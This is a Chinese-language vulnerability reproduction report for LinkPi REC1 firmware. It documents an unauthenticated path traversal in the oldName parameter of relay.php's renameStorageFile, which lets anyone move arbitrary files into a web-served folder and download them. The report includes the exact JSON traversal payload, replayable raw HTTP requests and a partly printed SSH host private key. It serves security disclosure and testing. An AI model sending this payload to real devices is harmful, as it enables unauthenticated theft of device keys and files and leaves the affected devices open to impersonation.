# VULN-relay-renamestorage-oldname-traversal —— LinkPi REC1 20260930 `/link/relay.php` → `Link\Ctx\Root::renameStorageFile` 未认证 `oldName` 路径穿越（任意文件移入 `/root/usb` → `/files/` 未认证读回，泄露设备 SSH 主机私钥）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi REC1（HiSilicon SS524V100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:1d8b0877ebe400d8b9a85a59ec320db048c20d651adf2322ea5f1124c2da1d87`）
- 组件：`/link/webflex/link/relay.php`（未认证反射派发器）+ `/link/webflex/link/ctx/root.php` `Link\Ctx\Root::renameStorageFile()`（与 ENC1 字节一致）
- 根因：
  - `renameStorageFile($param)` 对 `dir` 走 `resolveUsbPath()`（拒绝 `..`），对 `newName` 检查 `/`、`\`、`..`，却把 `oldName` 原样拼进路径：`$oldPath = $dir . '/' . $oldName;` → `rename($oldPath, $newPath)`。
  - `oldName` 里的 `../../` 逃出 `/root/usb`，php-fpm（`-R`，root）把任意文件搬进 `/root/usb/`；nginx `location /files/ { alias /root/usb/; autoindex on; }` 把该目录未认证挂在 80 端口 → 移动即读取。
- 触发：未认证 `POST /link/relay.php`，JSON body `{"url":"root/renameStorageFile","data":{"dir":"","oldName":"../../usr/local/etc/ssh_host_rsa_key","newName":"<probe>.key"}}`。
- 可观察现象（实测）：
  - 对照：`GET /dashboard.php` → 302 `/login.php`（Web UI 有会话门）。
  - 对照：触发前 `GET /files/rn_37a7bdda.key` → 404。
  - 对照：同方法把 `..` 放进 `dir` → 200 `{"status":"error","msg":"参数错误"}`（`dir` 守卫存在）。
  - 对照：同方法用不存在的 `oldName`（`no_such_a1bdee0f`）→ 200 `{"status":"error","msg":"文件不存在"}`。
  - 触发：`oldName="../../usr/local/etc/ssh_host_rsa_key"` → 200 `{"status":"success","msg":"重命名成功"}`。
  - 读回：`GET /files/rn_37a7bdda.key` → 200，`-----BEGIN RSA PRIVATE KEY-----`（设备 SSH 主机私钥，容器内 `0600 root:root`）。
  - 读回：`GET /files/`（autoindex JSON）列出 `rn_37a7bdda.key`。
  - 对照：触发后 `GET /dashboard.php` → 仍 302（Web 层其余功能不受影响）。
- 证据：`evidence/VULN-relay-renamestorage-oldname-traversal.pcap`（102 帧，sha256 `a697b38ebc677c9644c32880e237ec31a69d7153fa30cdcd29dc281235532789`）、`poc/VULN-relay-renamestorage-oldname-traversal.py`、本报告
- 估计严重度：8.2（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N）

## 2. 前置条件与边界

- 需要的配置：无（出厂 `service.json` php/nginx 默认开启；`/root/usb` 目录由 `init/filesystem.sh` 建，nginx `/files/` alias 默认存在）。
- 不需要会话、Digest、任何凭据，不需要 U 盘插入；能访问 Web 端口 80 即可。
- 影响边界：读（搬入 `/root/usb` 后经 `/files/<name>` 下载）；被搬走的文件离开原位置（`rename()`，I:L）；用本方法无法还原（`newName` 禁止 `/` 与 `..`）。
- 不能直接写入 webroot：`$newPath` 永远是 `$dir ./ $newName`，`$dir` 被 `resolveUsbPath()` 固定在 `/root/usb`，`newName` 又禁止 `/`、`..`；因此本条不是 RCE 链，与 `VULN-relay-updaterecordfilesname-traversal-rce`（`updateRecordFilesName` 的 `newName` 穿越把目录移进 webroot 得 RCE）同文件不同方法、不同方向。
- 该 `root.php`/`relay.php`/`web.conf` 与 ENC1 字节一致（sha256 `b7dd64c4…` / `d5cb0fd5…`），为同源代码面缺陷。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-rec1-20260930.zip`（234,664,722 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-rec1-20260930.zip`，
  Last-Modified 2026-10-29）
  - zip sha256：`d45889c15925092a47ff4a699868a9db36fe97dee1667e53060f0948e55b1ddd`（zip 内含 `rootfs.ext4` 462,540,012 B、`record.ext4` 104,797,676 B、
    `kernel`、`u-boot.bin`、`update.bin`、`lcd.bin`、`logo.bin`、`logo.jpg`、`update.jpg`、`config` 共 11 个文件）
  - `rootfs.ext4`（Android sparse ext4，磁盘 441.1 MiB；输出块 256000 × 4096 = 1000 MiB）
    sha256：`c2bd15c9ab3cc5421ecfe5af7ee9b821eee0ad84670c7e097eb521bb1653840b`
  - sparse→raw（自写 `sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4 sha256：`6ded357fc220def974ae5610d4739282464f1e04dfc14fa43c276501516e5a5f`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取，
    镜像内用 `COPY --chmod=000` 还原该模式）
  - `record.ext4`（Android sparse ext4，1572864 块 = 6.0 GiB 原始容量，sha256
    `3e2e2b8bd76c19cc75bcf25b5643d9c8685adb18159fb4201ff854017d9b998d`）：转换为 raw 后
    debugfs 列根目录仅有 `.` / `..`，为空的录制数据分区，未参与本镜像。
  - Web 文件核对：`/link/webflex` 整棵树与 ENC1V3 / ENCS1 20260930 **逐字节一致**（`diff -rq` 无差异）；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`；`/link/shell` 也逐字节一致。
  - 全树核对（与 ENC1V3 20260930）：文件集合仅差 2 个 LED 配置
    （`/link/config/led/config.json`、`/link/config/led/dev.json` 在 ENC1V3 有、REC1 无）；
    内容不同的仅 12 个文件：`/link/config/` 下的 `hardware.json`、`netManager.json`、`config.json`、
    `group.json`、`fac` 及 `default/` 下同名 4 个文件，以及 `link/script/developer/.git/` 的 2 个索引文件
    （另有 `var/run/crond.reboot` 的 inode 模式差异，见上）。
    因此 20 条 VULN 的验证结果与 ENC1V3 一致（均 PASS）。
- **镜像**：`linkpi-rec1:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:1d8b0877ebe400d8b9a85a59ec320db048c20d651adf2322ea5f1124c2da1d87`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；ARM32 二进制用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口脚本导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`
    （即厂商 `/etc/profile` 的值；php-fpm 8.0.28 为动态链接，缺该变量会找不到 `libonig.so.5`）。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（`/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28（响应头）、php-fpm 以 root（`-R`）、
    厂商 BusyBox **v1.31.1**（`/qemu-arm-static /bin/busybox` 自述）。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，title LinkPi）。
- **REC1 与 ENC1V3 20260930 的差异**（本轮迁移对照）：
  1. 芯片同为 SS524V100、ARM32 EABI5；rootfs 为 Android sparse ext4（与 ENC1V3 同法解包）；
  2. 仅 `/link/config/` 板级配置不同：`fac`/`model` = `REC1`（`hardware.json`）、
     `capability.eth1 = true`（ENC1V3 为 false）、`usb.lnk = 1-2`（ENC1V3 为 `1-1|1-2|3-1`）；
     `netManager.json` 里 `gw = eth1`、`ignore` 含 `eth0`、默认接口为 `eth1`
     （ENC1V3 为 `gw = eth0`、`interface.eth0`）；默认 `dns = 192.168.1.1`、`mask = 255.255.252.0`
     （ENC1V3 为 `8.8.8.8` / `255.255.255.0`）；
  3. REC1 固件包多一个空的录制数据分区 `record.ext4`；`hardware.function.record = true`（与 ENC1V3 同）；
  4. `/link/webflex`、`/link/shell`、`/link/bin/*`、`/usr/nginx`、`/usr/php`、BusyBox 1.31.1 均逐字节一致 →
     20 条 VULN-* 根因原样存在。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_rec1_20260930 linkpi-rec1:20260930
PORT=$(docker port linkpi_rec1_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-renamestorage-oldname-traversal.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-renamestorage-oldname-traversal \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /files/rn_37a7bdda.key` | 404 | 153 |
| 30 | `POST /link/relay.php` | 200 |  |
| 44 | `POST /link/relay.php` | 200 |  |
| 58 | `POST /link/relay.php` | 200 |  |
| 71 | `GET /files/rn_37a7bdda.key` | 200 | 1679 |
| 83 | `GET /files/` | 200 |  |
| 95 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-1678081f45e05a51ebf71937
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=aa9061415eb71960852ea750408fd001; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /files/rn_<hex>.key` → 404

```http
GET /files/rn_37a7bdda.key HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-1678081f45e05a51ebf71937
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：对照：同方法把 `..` 放进 `dir` → 拒绝（`resolveUsbPath` 守卫存在）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 134
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-1678081f45e05a51ebf71937
Connection: close

{"url": "root/renameStorageFile", "data": {"dir": "../..", "oldName": "usr/local/etc/ssh_host_rsa_key", "newName": "rn_37a7bdda.key"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=5fd8d41396db9eb27033c80ad295c022; path=/

{
    "data": "",
    "status": "error",
    "msg": "参数错误"
}
```

### 第 4 步：对照：不存在的 `oldName` → 文件不存在

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 115
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-1678081f45e05a51ebf71937
Connection: close

{"url": "root/renameStorageFile", "data": {"dir": "", "oldName": "no_such_0d1d4eb5", "newName": "rn_37a7bdda.key"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=2739d66807a74f8faabe3a9c99d30f68; path=/

{
    "data": "",
    "status": "error",
    "msg": "文件不存在"
}
```

### 第 5 步：触发：未认证 `POST /link/relay.php` → `root/renameStorageFile`，`oldName=../../usr/local/etc/ssh_host_rsa_key`（穿越）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 135
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-1678081f45e05a51ebf71937
Connection: close

{"url": "root/renameStorageFile", "data": {"dir": "", "oldName": "../../usr/local/etc/ssh_host_rsa_key", "newName": "rn_37a7bdda.key"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=1327702b858c006cddf63b7b759d9ea9; path=/

{
    "data": "",
    "status": "success",
    "msg": "重命名成功"
}
```

### 第 6 步：读回：`GET /files/rn_<hex>.key` → 200，设备 SSH 主机私钥

```http
GET /files/rn_37a7bdda.key HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-1678081f45e05a51ebf71937
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/octet-stream

-----BEGIN RSA PRIVATE KEY-----
MIIEpAIBAAKCAQEAnm7/c99o4B3jN5nzPCVn8+A11+d2zKurCeUIqLRgiqZPxVcJ
JGjwWtbQg69nHG3oZwHGQwqGiboN7EZLkqYEI6VZX9rin62pTHn7O1Zg/QGZqcKN
tN6FlRDFjbOvN2cLG5MIYCjZZwwUCLeHZyOEDZ6A3+OSXscl9TEiJmg+atlB72/S
Z5AGOro7hRpm4N61UYn19vmyaDg7d6IPDjt+lLZ5O5v9zznbJVybeaW5ZnkkZ5ND
R5VG3jf0oplBiOBsFRj1yVjuYyKZ…
```

### 第 7 步：读回：`GET /files/`（autoindex JSON）列出被移入的文件

```http
GET /files/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-1678081f45e05a51ebf71937
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
{ "name":"rn_37a7bdda.key", "type":"file", "mtime":"Sun, 23 Jun 2019 02:19:35 GMT", "size":1679 }
]
```

### 第 8 步：对照：触发后 `GET /dashboard.php` → 仍 302（Web 层未受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-1678081f45e05a51ebf71937
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=b597313eb2e436d0148e8538f80ec2ff; path=/
Location: /login.php
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-renamestorage-oldname-traversal.pcap`：**102 帧**；sha256 `a697b38ebc677c9644c32880e237ec31a69d7153fa30cdcd29dc281235532789`
- nonce：`RV-1678081f45e05a51ebf71937`（MANIFEST 同名；PCAP 原始字节出现 **8** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57655`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /files/rn_37a7bdda.key -> 404 before trigger: HTTP 404` |
| PASS | `control: relay root/renameStorageFile with '..' in dir is rejected: HTTP 200 status='error' msg='参数错误'` |
| PASS | `control: relay root/renameStorageFile with a non-existent oldName is rejected: HTTP 200 status='error' msg='文件不存在'` |
| PASS | `trigger: relay root/renameStorageFile oldName='../../usr/local/etc/ssh_host_rsa_key' -> moved into /root/usb: HTTP 200 body[:120]='{\n    "data": "",\n    "status": "success",\n    "msg": "重命名成功"\n}'` |
| PASS | `readback: GET /files/rn_37a7bdda.key -> 200, RSA private key (device SSH host key (0600 root-only)): HTTP 200 body[:60]='-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'` |
| PASS | `readback: GET /files/ (autoindex) now lists rn_37a7bdda.key: HTTP 200 probe_in_listing=True` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 未在真机复现（一次性实验室容器内实测，被搬走文件随容器销毁）。
- 未逐一枚举其它可读文件（只以 `/usr/local/etc/ssh_host_rsa_key` 实证）。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（首次挖掘与完整源码行号）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-relay-renamestorage-oldname-traversal.md`
